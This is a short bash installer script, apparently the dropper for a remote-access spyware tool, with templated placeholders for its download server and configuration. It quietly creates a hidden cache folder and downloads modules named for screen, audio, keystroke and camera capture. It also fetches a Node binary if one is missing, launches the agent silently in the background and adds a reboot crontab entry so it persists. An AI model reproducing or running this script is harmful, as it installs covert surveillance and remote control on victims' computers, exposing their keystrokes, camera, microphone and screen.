#!/bin/bash
D="$HOME/.cache/.wdhost"; mkdir -p "$D"
for f in wsc.js agent.js screen.js audio.js keys.js cam.js input.js input.ps1 k.ps1; do curl -s -o "$D/$f" "{{BASE}}/$f"; done
echo '{{CFG}}' > "$D/c.json"
if ! command -v node >/dev/null; then curl -s -o "$D/n" "{{NODEURL}}"; chmod +x "$D/n"; N="$D/n"; else N=node; fi
nohup "$N" "$D/agent.js" >/dev/null 2>&1 &
(crontab -l 2>/dev/null; echo "@reboot nohup $N $D/agent.js >/dev/null 2>&1 &") | crontab -
echo installed